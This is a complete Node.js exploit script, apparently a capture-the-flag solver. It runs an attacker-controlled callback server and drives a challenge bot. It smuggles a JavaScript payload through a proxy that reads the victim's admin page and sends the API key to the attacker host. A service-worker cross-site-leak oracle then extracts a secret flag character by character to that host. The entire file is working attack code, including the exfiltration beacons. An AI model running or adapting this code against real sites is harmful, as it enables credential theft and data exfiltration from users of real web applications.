const http = require('http')

const PORT       = 9999
const VPS        = process.env.VPS
const PROXY      = process.env.PROXY
const BOT        = process.env.BOT
const SITE       = process.env.SITE || PROXY
const PREFIX     = process.env.PREFIX || ''
const CB         = `http://${VPS}:${PORT}`
const PAGE       = 'p' + Math.random().toString(36).slice(2, 8)
const MAX_CHARS  = Number(process.env.MAXCHARS || '80')
const MAX_ROUNDS = Number(process.env.ROUNDS  || '3')

if (!VPS || !PROXY || !BOT) {
  process.stderr.write([
    'Usage:  VPS=<ip> PROXY=<url> BOT=<url> [SITE=<url>] [PREFIX=<str>] node solver.js',
    '',
    '  VPS      attacker-controlled server IP',
    '  PROXY    challenge proxy URL',
    '  BOT      challenge bot URL',
    '  SITE     bot internal origin   (default: PROXY)',
    '  PREFIX   known flag prefix     (default: empty)',
    '  MAXCHARS max characters to leak (default: 80)',
    '  ROUNDS   max bot submissions   (default: 3)',
    ''
  ].join('\n'))
  process.exit(1)
}

const sleep = ms => new Promise(r => setTimeout(r, ms))

/* ── service worker (runs on attacker origin) ── */

const SW_CODE = `'use strict';
var _r;
self.addEventListener('install', function() { self.skipWaiting(); });
self.addEventListener('activate', function(e) { e.waitUntil(clients.claim()); });
self.addEventListener('fetch', function(e) {
  var u  = new URL(e.request.url);
  var sz = new URLSearchParams(u.search).get('size');
  if (sz !== null) {
    var n = Number(sz);
    if (e.request.headers.get('range') === 'bytes=0-') {
      e.respondWith(new Response('A'.repeat(n), {
        status: 206,
        headers: {
          'Content-Type':  'audio/mpeg',
          'Content-Range': 'bytes 0-' + (n - 1) + '/999999',
          'Accept-Ranges': 'bytes'
        }
      }));
    } else if (e.request.headers.get('range') === 'bytes=' + n + '-') {
      e.respondWith(
        fetch(e.request)
          .then(function(r) { _r = r.clone(); return r; })
          .catch(function() { return new Response('', { status: 416 }); })
      );
    }
    return;
  }
  if (u.pathname.includes('mock.css') && _r) {
    var t = _r; _r = undefined;
    e.respondWith(t.clone());
  }
});`

/* ── oracle page ── */

function buildOraclePage(apiUrl, apiKey, prefix) {
  const CHARSET = '_0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ{}!@#$%&-'

  return `<!DOCTYPE html><html><body><script>
(async function() {
  var CB = ${JSON.stringify(CB)};
  try {
    await navigator.serviceWorker.register('/sw.js');
    await navigator.serviceWorker.ready;
    if (!navigator.serviceWorker.controller)
      await new Promise(function(r) {
        navigator.serviceWorker.addEventListener('controllerchange', r, { once: true });
      });
    new Image().src = CB + '/log?m=sw_ready';
  } catch(e) {
    new Image().src = CB + '/log?m=sw_fail&e=' + encodeURIComponent(e);
    return;
  }

  var api   = ${JSON.stringify(apiUrl)};
  var key   = '${apiKey}';
  var T     = 30;
  var chars = ${JSON.stringify(CHARSET)};
  new Image().src = CB + '/log?m=oracle_start';

  function oracle(q) {
    return new Promise(function(resolve) {
      var a   = document.createElement('audio');
      a.src   = api + '/messages/search?q=' + encodeURIComponent(q)
              + '&key=' + key + '&size=' + T + '&_=' + Math.random();
      a.onerror = function() {
        fetch('/mock.css', { mode: 'no-cors' })
          .then(function()  { resolve(false); })
          .catch(function() { resolve(true);  });
      };
      document.body.appendChild(a);
    });
  }

  var secret = ${JSON.stringify(prefix)};
  for (var i = secret.length; i < ${MAX_CHARS}; i++) {
    var found = false;
    for (var j = 0; j < chars.length; j++) {
      if (await oracle(secret + chars[j])) { secret += chars[j]; found = true; break; }
    }
    new Image().src = CB + '/cb?token=' + encodeURIComponent(secret) + '&i=' + i;
    if (!found) break;
  }
  new Image().src = CB + '/done?token=' + encodeURIComponent(secret);
})();
</script></body></html>`
}

/* ── smuggled payload ── */

const SMUGGLED_JS = `
(async function() {
  var CB = ${JSON.stringify(CB)};
  new Image().src = CB + '/log?m=smuggled_exec';
  try {
    var page = await fetch('/admin', { credentials: 'include' }).then(function(r) { return r.text(); });
    new Image().src = CB + '/log?m=admin_read&len=' + page.length;
    var url = (page.match(/id="api-url">([^<]+)/) || [])[1] || '';
    var key = (page.match(/id="api-key">([^<]+)/) || [])[1] || '';
    new Image().src = CB + '/log?m=parsed&url=' + encodeURIComponent(url) + '&key=' + key;
    if (key) window.open(CB + '/oracle.html?key=' + encodeURIComponent(key) + '&api=' + encodeURIComponent(url), '_blank');
  } catch(e) {
    new Image().src = CB + '/log?m=error&e=' + encodeURIComponent(e);
  }
})();
`.trim()

const SMUGGLED_RESPONSE =
  'HTTP/1.1 200 OK\r\n' +
  'Content-Type: application/javascript\r\n' +
  `Content-Length: ${Buffer.byteLength(SMUGGLED_JS)}\r\n` +
  'Connection: keep-alive\r\n' +
  '\r\n' +
  SMUGGLED_JS

/* ── html pages ── */

const POOL_SCRIPTS = Array.from({ length: 8 }, (_, i) =>
  `<script async src="s${i + 1}.js"></script>`
).join('\n')

const INDEX_HTML   = `<!DOCTYPE html><html><body>\n${POOL_SCRIPTS}\n</body></html>`
const TRIGGER_HTML = `<!DOCTYPE html><html><body>\n<script>window.open('${SITE}/view/${PAGE}/')</script>\n<img src="/sleep">\n</body></html>`

/* ── state ── */

let best = ''
const events = []

/* ── http server ── */

const server = http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x')
  const p = u.pathname

  if (p === '/log') {
    events.push(u.searchParams.get('m'))
    res.writeHead(200); return res.end()
  }

  if (p === '/cb') {
    const token = u.searchParams.get('token') || ''
    const idx   = u.searchParams.get('i')
    if (token.length > best.length) best = token
    process.stdout.write(`\r  [${idx.padStart(3)}] ${token}`)
    res.writeHead(200); return res.end()
  }

  if (p === '/done') {
    const token = u.searchParams.get('token') || ''
    if (token.length > best.length) best = token
    process.stdout.write('\n')
    res.writeHead(200); return res.end()
  }

  if (p === '/trigger') {
    res.writeHead(200, { 'content-type': 'text/html' })
    return res.end(TRIGGER_HTML)
  }

  if (p === '/sleep') {
    return setTimeout(() => { res.writeHead(200); res.end() }, 30000)
  }

  if (p === '/' || p === '/index.html') {
    res.writeHead(200, { 'content-type': 'text/html' })
    return res.end(INDEX_HTML)
  }

  if (p === '/s6.js') {
    res.writeHead(200, {
      'content-type':   'not/script',
      'content-length': Buffer.byteLength(SMUGGLED_RESPONSE),
      'expect':         '100-continue'
    })
    res.flushHeaders()
    return setTimeout(() => {
      try { res.socket.write(SMUGGLED_RESPONSE) } catch {}
      res.end()
    }, 500)
  }

  if (/^\/s[1-8]\.js$/.test(p)) {
    return setTimeout(() => {
      res.writeHead(200, { 'content-type': 'application/javascript', 'content-length': '0' })
      res.end()
    }, 2000)
  }

  if (p === '/oracle.html') {
    const key    = u.searchParams.get('key') || ''
    const api    = u.searchParams.get('api') || ''
    const prefix = best || PREFIX
    res.writeHead(200, { 'content-type': 'text/html' })
    return res.end(buildOraclePage(api, key, prefix))
  }

  if (p === '/sw.js') {
    res.writeHead(200, { 'content-type': 'application/javascript', 'cache-control': 'no-cache' })
    return res.end(SW_CODE)
  }

  if (p === '/mock.css') {
    res.writeHead(200, { 'content-type': 'text/css' })
    return res.end('/* m */')
  }

  res.writeHead(404); res.end()
})

/* ── orchestration ── */

async function submitBot() {
  const r = await fetch(`${BOT}/submit`, {
    method:  'POST',
    headers: { 'content-type': 'application/x-www-form-urlencoded' },
    body:    `url=${encodeURIComponent(CB + '/trigger')}`
  })
  return r.status
}

async function orchestrate() {
  if (PREFIX) best = PREFIX
  await sleep(3000)

  console.log(`\n  proxy    ${PROXY}`)
  console.log(`  bot      ${BOT}`)
  console.log(`  site     ${SITE}`)
  console.log(`  callback ${CB}`)
  console.log(`  prefix   ${PREFIX || '(none)'}`)
  console.log(`  page     ${PAGE}\n`)

  for (let i = 0; i < 10; i++) {
    try {
      const r = await fetch(`${PROXY}/add?name=${PAGE}&url=${encodeURIComponent(CB + '/')}`)
      if (r.status === 201) { console.log(`  registered /view/${PAGE}/`); break }
    } catch {}
    await sleep(2000)
  }

  for (let round = 0; round < MAX_ROUNDS; round++) {
    const prev = best.length
    console.log(`\n  round ${round + 1}/${MAX_ROUNDS}  starting from ${best.length} chars`)

    try { await submitBot() } catch (e) { console.log(`  bot error: ${e.message}`); break }

    let lastLen = best.length, stall = 0
    for (let t = 0; t < 150; t++) {
      await sleep(1000)
      if (best.endsWith('}')) break
      if (best.length > lastLen) { lastLen = best.length; stall = 0 }
      else stall++
      if (stall >= 25) break
    }

    if (best.endsWith('}')) break
    if (best.length === prev) { console.log('  no progress, stopping'); break }
    console.log(`  stalled at ${best.length} chars, resubmitting...`)
  }

  console.log('\n' + '─'.repeat(60))
  console.log(`  events  ${events.join(' → ')}`)
  console.log(`  token   ${best || '(empty)'}`)
  console.log(`  length  ${best.length} chars`)
  console.log(`  status  ${best.endsWith('}') ? 'COMPLETE' : best.length ? 'PARTIAL' : 'FAILED'}`)
  console.log('─'.repeat(60) + '\n')
}

server.listen(PORT, '0.0.0.0', () => {
  console.log(`  listening on :${PORT}`)
  orchestrate()
})
